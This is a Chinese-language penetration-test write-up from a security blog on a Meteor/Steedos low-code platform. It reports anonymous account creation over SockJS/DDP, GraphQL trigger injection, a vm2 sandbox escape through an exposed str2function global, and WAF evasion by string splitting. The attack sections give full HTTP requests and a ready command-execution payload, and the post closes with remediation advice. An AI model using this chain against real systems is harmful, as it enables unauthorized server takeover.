#  记一次从SockJS DDP匿名注册到GraphQL命令执行打穿分享  
原创 tangkaixing
                    tangkaixing  开心网安   2026-11-30 08:05  
  
**免责声明**  
  
由于传播、利用本公众号开心网安所提供的信息而造成的任何直接或者间接的后果及损失，均由使用者本人负责，公众号开心网安  
及作者不为**此**  
承担任何责任，一旦造成后果请自行承担！如需要转载等，请标注文章来源。如有侵权烦请告知，我们会立即删除并致歉，谢谢！  
  
  
前言  
  
在对某  
低代码业务平台的授权渗透测试中，由 SockJS/Meteor DDP 通道的匿名注册入口出发，经 DDP 协议握手 → 零凭据创建用户并获取 token → GraphQL Schema 能力探测 → 自定义对象创建 → 服务端触发器注入 → vm2 沙箱逃逸，最终在平台应用服务器上实现任意系统命令执行并拿到同步回显。  
  
正文  
  
一、前期侦察：端口与服务识别  
  
目标站点对外开放多个端口，经tscan初步探测识别出以下核心服务：  
  
![](https://mmbiz.qpic.cn/sz_mmbiz_png/xqXavzxLiaDRaefYYqm3UmbNkXHQ4zBiam2VKVGACsa1vic1mxSyRq1lbloSomatOpDltZo7SKPyfnSyb21n0KyRMc37Zctwu1MlCg1oMA6tTA/640?wx_fmt=png&from=appmsg "")  
  
其中   
**23010 端口**  
承载的是一套基于 Meteor + Steedos 的低代码平台，栈特征如下：  
  
前端框架：Meteor (DDP over SockJS)  
  
GraphQL 引擎：Apollo Server (Steedos 内置)  
  
后端运行时：Node.js v14.19.0 / Linux x64  
  
沙箱：vm2（用于执行租户自定义触发器脚本）  
  
前端 WebSocket 降级通道：SockJS  
  
在抓包分析过程中，注意到   
GET /sockjs/info  
 返回了标准 SockJS 服务信息：  
```
GET /sockjs/info HTTP/1.1   #SockJS 端点未鉴权
Host: target.example.com:23010

HTTP/1.1 200 OK
Content-Type: application/json; charset=UTF-8
Access-Control-Allow-Origin: *
Server: WAF

{"websocket":true,"origins":["*:*"],"cookie_needed":false,"entropy":3125871465}
```  
  
![](https://mmbiz.qpic.cn/mmbiz_png/xqXavzxLiaDQ8WbaDGFmhJ4BkUo9xCl1sQibicSj8HicVnRicYBk7W3Yw7HuoNib4kbib17u07zxLQRPNp1yZATzuIbF2j5jXud2c3ynRibnm7kGAEE/640?wx_fmt=png&from=appmsg "")  
  
二、入口突破：SockJS DDP 零凭据注册  
  
2.1 Meteor DDP 协议背景如下：  
  
Meteor DDP（Distributed Data Protocol）是 Meteor 框架的 RPC + 实时数据同步协议。其核心消息格式为 JSON 对象，通过 msg 字段区分类型：  
  
connect —— 建立 DDP 会话  
  
method —— 远程方法调用（RPC）  
  
connected / result —— 服务端响应  
  
在标准部署中，DDP 通过 WebSocket 传输；当 WebSocket 不可用时，会降级至 SockJS（HTTP long-polling）。SockJS 使用以下端点：  
  
![](https://mmbiz.qpic.cn/mmbiz_png/xqXavzxLiaDRpahoyXLTibzCiaLJ2Tms94hEQ8YTIYQEWpOOzcQxWj26ASjAcGB4iaOnAgF8b9mQbhA2ic9ebTibQKwoNxjG4zJ0iaFbtZEIOxjXW4/640?wx_fmt=png&from=appmsg "")  
  
关键点：  
  
createUser 是 Meteor accounts 包内置的 DDP method  
  
如果服务端未显式关闭 createUser，匿名客户端可以直接调用  
  
但在此之前必须先发送 connect 消息建立 DDP 会话（这是 SockJS 层面之上的 DDP 协议要求）  
  
2.2 完整 SockJS/DDP 注册流程  
  
目标平台的站点设置面板显示 enable_register = false、enable_password_login = false，但这种配置只限制了 Web 前端的注册入口，并未阻断 DDP 层的原生 createUser 调用。  
  
Step 1 — SockJS 服务探测  
```
GET /sockjs/info HTTP/1.1
Host: target.example.com:23010

HTTP/1.1 200 OK
{"websocket":true,"origins":["*:*"],"cookie_needed":false,"entropy":3125871465}
#确认cookie_needed: false，匿名可交互。选择 SockJS xhr 通道而非 WebSocket
```  
```
Step 2 — 打开 SockJS 长轮询传输
Step 3 — DDP connect：建立 DDP 会话
Step 4 — 轮询 xhr 获取 DDP connect 响应
Step 5 — DDP createUser：零凭据注册账号
   2-5步骤具体请求就不展示了，流程大概都是这个样
```  
  
**Step 6 — 轮询 xhr 获取 createUser 结果**  
```
POST /sockjs/000/ddpDemo2026/xhr HTTP/1.1
Host: target.example.com:23010
Content-Length: 0

HTTP/1.1 200 OK
Content-Type: application/javascript; charset=UTF-8
Content-Length: 439

a["{\"msg\":\"added\",\"collection\":\"users\",\"id\":\"<USER_ID>\",\"fields\":{\"username\":\"zzq_test\",\"emails\":[{\"address\":\"zzq_test@test.com\",\"verified\":false}]}}","{\"msg\":\"updated\",\"methods\":[\"2\"]}","{\"msg\":\"result\",\"id\":\"2\",\"result\":{\"id\":\"<USER_ID>\",\"token\":\"<TOKEN>\",\"tokenExpires\":{\"$date\":1803549281232},\"type\":\"password\"}}"]
```  
  
![](https://mmbiz.qpic.cn/sz_mmbiz_png/xqXavzxLiaDTzhZNN5Dib1Q5d2wQG6ibUjQaHVGQl2HNrhg5c55EhN02RGeAEsxs65GA3JG2Hib0lyCzzZBo90cmGYn3rRSibibygOxO7ch2991As/640?wx_fmt=png&from=appmsg "")  
  
**Step 7 — 用 token 验证 GraphQL 访问权限**  
```
POST /graphql HTTP/1.1
Host: target.example.com:23010
X-Auth-Token: <TOKEN>
X-User-Id: <USER_ID>
Content-Type: application/json

{"query":"{ me: space_users__count  oc: objects__count  ofc: object_triggers__count }"}

HTTP/1.1 200 OK
Content-Type: application/json

{"data":{"me":1,"oc":21,"ofc":0},...}
```  
  
![](https://mmbiz.qpic.cn/mmbiz_png/xqXavzxLiaDSoCRibiaTfgfkpJDCAM6Fa4jnJMgswxw7DNJtZSc5bibYRPZz2eZbZs7uYdEHmk9B73BZp8dibnQotv5UzUfocx2iauhbT2A1iaOjDc/640?wx_fmt=png&from=appmsg "")  
## 三、GraphQL 攻击面探测  
### 3.1 Schema 能力枚举  
  
持有token 后，对 GraphQL 端点发起 Introspection 查询以获取完整 Schema：  
```
POST /graphql HTTP/1.1
Host: target.example.com:23010
X-Auth-Token: <TOKEN>
X-User-Id: <USER_ID>
Content-Type: application/json

{"query":"{ __schema { types { name fields { name type { name kind } } } } }"}
```  
  
![](https://mmbiz.qpic.cn/sz_mmbiz_png/xqXavzxLiaDR2mP1bF4GtzIRrvMYV0h0F4qwxaxfnk0p8ft7mOB7ichib6QxMw51gbbiaZhNz7QSEm2SWeaqCxq4kicIqxniceicxmicVfuEwKiaMR0M/640?wx_fmt=png&from=appmsg "")  
### 3.2 能力验证  
  
**自定义对象创建：**  
```
POST /graphql HTTP/1.1
Host: target.example.com:23010
X-Auth-Token: <TOKEN>
X-User-Id: <USER_ID>
Content-Type: application/json

{"query":"mutation{ objects__upsert(id:\"ddp_obj__c\", doc:{name:\"ddp_obj__c\",label:\"ddp demo\",is_enable:true,custom:true}){ _id name owner space } }"}

HTTP/1.1 200 OK
{"data":{"objects__upsert":{"_id":"ddp_obj__c","name":"ddp_obj__c","owner":"<USER_ID>","space":"<SPACE_ID>"}}}
```  
  
直接调用   
objects__upsert  
 创建业务对象成功。  
owner  
 指向当前低权用户、  
space  
 为用户私有空间。  
**对象创建没有无角色校验。**  
  
**触发器写入：**  
```
POST /graphql HTTP/1.1
Host: target.example.com:23010
X-Auth-Token: <TOKEN>
X-User-Id: <USER_ID>
Content-Type: application/json

{"query":"mutation{ object_triggers__insert(doc:{_id:\"probe_trg\",name:\"probe_trg\",listenTo:\"ddp_obj__c\",when:[\"beforeInsert\"],isEnabled:true,handler:\"console.log('hello')\"}){ _id } }"}

HTTP/1.1 200 OK
```  
  
**handler 字段可为任意 JavaScript 代码，且写入动作不受角色限制。**  
  
到这里，入口已经非常明确撒：可以自由创建业务对象并在其上挂载任意 JavaScript 触发器，这些代码将在服务端真实执行。接下来需要思考的问题只有一个——  
**沙箱强度如何，是不是可以得吃？**  
## 四、沙箱侦察与逃逸原语发现  
### 4.1 vm2 沙箱环境测绘  
### 首先我先用信息探针逐项测绘触发器执行上下文对比如下：  
  
![](https://mmbiz.qpic.cn/sz_mmbiz_png/xqXavzxLiaDRMwp5oaWN5PNUhGtG3mhib7jKd3putP477e8TmRNsbdUt7T1icDUSJ3Ie4eaWQh0MQYtZRjWCEbiarncWr7W6upibInl8fNerDRcQ/640?wx_fmt=png&from=appmsg "")  
### vm2 沙箱做了基础防护：process.mainModule 和 process.binding 均返回 undefined。实测经典构造器链逃逸在此无效：  
```
var F = this.constructor.constructor;
var P = F('return process')();
// P === process 为 true，但 P.mainModule 仍为 undefined
// 沙箱内 constructor.constructor 指向的仍是沙箱内部的 Function
```  
### 4.2 str2function：沙箱的后门  
  
在对   
globalThis  
 的枚举中，发现一个名为   
str2function  
 的全局函数。根据命名推测，这是平台用于将触发器   
handler  
 字段（字符串形式的 JS 源码）编译为可执行函数的工具。  
  
关键对比实验如下：  
  
![](https://mmbiz.qpic.cn/sz_mmbiz_png/xqXavzxLiaDQnLiclA7zicib4l5IqK1jIyn47kN7ic4kiaswrBIjqubHR4aP2aIRjbLnNU9DxDGh0oOGeoaswhkcx4jibWOayaxLXicgclA8X7Wke0I/640?wx_fmt=png&from=appmsg "")  
### 核心差异：  
```
// 在 vm2 沙箱内部直接用 new Function
var F = this.constructor.constructor;   // 沙箱 Function
F('return process')().mainModule  →  undefined  // ❌ 逃逸失败

// 通过平台注入的 str2function
str2function('return process')().mainModule  →  [object Object]  // ✅ 逃逸成功
```  
  
![](https://mmbiz.qpic.cn/mmbiz_png/xqXavzxLiaDRVQF91esX5moia3HLd2ZibAe2j6XkgickZw2icVM8vfKgibLfFibof87dT2QzEqibXOmxnQTr9ocoEXhTxh7AFsKjkIaIurHFSfcfjwI/640?wx_fmt=png&from=appmsg "")  
  
![](https://mmbiz.qpic.cn/mmbiz_png/xqXavzxLiaDRljp0MIM0gyibaFqcsCtUZKAkicnZSf7tSicd2FUjocbqfkVlWbCmDibVGLhHMbk8BIpHyFF4soKtzgM53nCBGpxJt3UflcdHwQAc/640?wx_fmt=png&from=appmsg "")  
## 五、命令执行回显与 WAF 绕过  
  
**拿到宿主的 require 之后，命令执行的路径已经非常直观必须绕过waf：**  
```
// 一行搞定：拿宿主 process → mainModule → require → child_process → 执行命令 → 抛异常回显
throw new Error(
  'RCE:' + str2function('return process')()
             .mainModule
             .require('child_' + 'process')    // 字符串拼接绕过 WAF
             ['exec' + 'Sync']('id')           // 括号记法绕过 WAF
             .toString()
);
```  
  
**绕过就使用字符串运行时拼接：**  
```
// ❌ 被 WAF 461 拦截
require('child_process').execSync('id')
// ✅ 绕过
require('child_' + 'process')['exec' + 'Sync']('id')
```  
  
两种同时使用：  
- **字符串加法拆分**  
：  
'child_' + 'process'  
 → 绕过了   
child_process  
 关键词  
  
- **括号记法访问**  
：  
['exec' + 'Sync']  
 → 绕过了   
execSync  
 关键词  
  
WAF 仅对请求体做静态正则匹配，不具备代码语义分析能力，运行时拼接即可轻松绕过。  
  
****  
**完整的 GraphQL 攻击请求（单请求原子化——创建触发器 + 同请求触发命令执行）：**  
```
POST /graphql HTTP/1.1
Host: target.example.com:23010
X-Auth-Token: <TOKEN>
X-User-Id: <USER_ID>
Content-Type: application/json

{"query":"mutation($d:JSON,$r:JSON){ T: object_triggers__insert(doc:$d){ _id } R: ddp_obj__c__insert(doc:$r){ _id } }","variables":{"d":{"_id":"ddp_trg_rce","_name":"ddp_trg_rce","name":"ddp_obj_c_trg","listenTo":"ddp_obj__c","when":["beforeInsert"],"isEnabled":true,"handler":"throw new Error('STEP7_RCE:'+str2function('return process')().mainModule.require('child_'+'process')['exec'+'Sync']('id').toString());"},"r":{"_id":"ddp_rec"}}}
```  
  
![](https://mmbiz.qpic.cn/mmbiz_png/xqXavzxLiaDQFnHAOCgtfNY9bPibwSlVUWib6eD8Jibj5wuXWwYGQzv5L5bgB66M0oTg7iagSvqrvbpMka5gFfYgpSnRWS8qGLjaL0wWVnyTBkAM/640?wx_fmt=png&from=appmsg "")  
  
平台设计上把服务端异常消息原样返回给了客户端——这恰好成为攻击者的  
**同步命令回显通道**  
。不需要外带 DNS/HTTP、不需要反弹 Shell，命令输出直接出现在 GraphQL 的   
errors[0].message  
 中。  
  
单请求内完成了四件事：  
1. 写入一个   
isEnabled=true  
 的服务端 JavaScript 触发器  
  
1. 同批调用被监听对象的   
insert  
 操作以触发 handler 执行  
  
1. handler 完成 vm2 逃逸 → 宿主 Node.js 模块系统调用 → 系统命令执行  
  
1. 命令 stdout 通过异常   
message  
 原样返回  
  
## 六、完整攻击链梳理如下：  
```
┌──────────────────────────────────────────────────────────────────┐
│  第〇步：匿名者（无任何凭据，无 Cookie，无 Token）                    │
│       │                                                            │
│  ┌───▼─────────────────────────────────────────────────────────┐ │
│  │ Step 1-2：SockJS 握手                                         │ │
│  │  GET  /sockjs/info          →  cookie_needed: false          │ │
│  │  POST /sockjs/.../xhr       →  SockJS open frame "o"         │ │
│  │  [纯 HTTP，无需 WebSocket，零鉴权]                              │ │
│  └───┬─────────────────────────────────────────────────────────┘ │
│       │                                                            │
│  ┌───▼─────────────────────────────────────────────────────────┐ │
│  │ Step 3-4：DDP 协议握手                                        │ │
│  │  xhr_send:  DDP connect     →  204（消息已接受）               │ │
│  │  xhr poll:  服务端响应      →  session=<SESSION_ID>           │ │
│  │  [DDP 层要求先 connect 才能调用 method]                        │ │
│  └───┬─────────────────────────────────────────────────────────┘ │
│       │                                                            │
│  ┌───▼─────────────────────────────────────────────────────────┐ │
│  │ Step 5-6：零凭据注册并获取 token                                │ │
│  │  xhr_send:  createUser      →  204                           │ │
│  │  xhr poll:  result = {id, token, tokenExpires}               │ │
│  │  [token 有效期 5 年，type=password，无需 login]               │ │
│  └───┬─────────────────────────────────────────────────────────┘ │
│       │                                                            │
│  ┌───▼─────────────────────────────────────────────────────────┐ │
│  │ Step 7-8：GraphQL 攻击面利用                                   │ │
│  │  objects__upsert             →  创建自定义对象                 │ │
│  │  object_triggers__insert     →  注入恶意 JS handler            │ │
│  │  + <对象>__insert（同请求）  →  触发 handler 执行              │ │
│  │  [三步均无角色/归属校验，低权用户默认可用]                       │ │
│  └───┬─────────────────────────────────────────────────────────┘ │
│       │                                                            │
│  ┌───▼─────────────────────────────────────────────────────────┐ │
│  │ Step 9：vm2 沙箱逃逸 → 系统命令执行                            │ │
│  │  str2function('return process')()                            │ │
│  │  → mainModule.require('child_process').execSync('id')        │ │
│  │  [str2function 在宿主 Realm 编译，绕过了 vm2 全部隔离]         │ │
│  │  [child_' + 'process'  字符串拼接绕过 WAF 正则]               │ │
│  │  throw new Error → GraphQL errors[0].message 同步回显         │ │
│  │  ✅ uid=1004(ielc)  gid=1004(ielc)  groups=1004(ielc)        │ │
│  └─────────────────────────────────────────────────────────────┘ │
└──────────────────────────────────────────────────────────────────┘
```  
  
总结  
  
**1. DDP 层的安全配置与 Web 前端需独立审核**  
  
前端关闭注册按钮 ≠ DDP 服务端   
createUser  
 被禁用。Meteor accounts 包的   
enable_register  
 配置项可能只影响 UI 渲染逻辑，而非 RPC 层的鉴权判断。  
**任何暴露 DDP 端点的 Meteor 应用都应显式禁用或 hook createUser method。**  
  
**2. DDP 协议要求先 connect 再 method 调用**  
  
DDP 层次结构为：SockJS（传输层）→ DDP connect（会话层）→ DDP method（应用层）。跳过 connect 直接调用 method 会返回   
"Must connect first"  
 错误。  
  
**3. 沙箱内不要注入宿主编译原语**  
  
str2function  
 的本质问题是  
**信任边界混淆**  
——它把宿主 Realm 的   
new Function  
 暴露给了沙箱内的不受信代码。正确做法是：  
- 在沙箱内部用   
vm.compileFunction()  
 编译（编译作用域留在沙箱）  
  
- 或做编译期/运行期分离（保存时在沙箱外编译为闭包，运行时在沙箱内调用）  
  
- 或改用   
isolated-vm  
（ivm）替代已停止维护的 vm2  
  
**4. 异常消息是外带通道**  
  
GraphQL 将服务端异常   
message  
 原样返回看似是开发便利（调试友好），但在攻击者视角下成为数据外带的直通管道。生产环境应只返回通用错误码 + 请求追踪 ID。  
  
**5. WAF 的基础局限**  
  
基于正则的请求体匹配面对运行时字符串拼接几乎无效。  
'child_' + 'process'  
 和   
['exec' + 'Sync']  
 两种基础技巧即可完全绕过。可靠的安全控制必须建立在服务端授权逻辑中，而非前端 WAF 规则上。  
  
附录  
  
https://github.com/meteor/meteor/blob/devel/packages/ddp/DDP.md  
  
https://docs.meteor.com/api/accounts  
  
https://github.com/sockjs/sockjs-node  
  
https://github.com/patriksimek/vm2  
  
https://github.com/steedos/steedos-platform  
  
https://www.apollographql.com/docs/apollo-server/data/errors/  
  
  
****  
****  
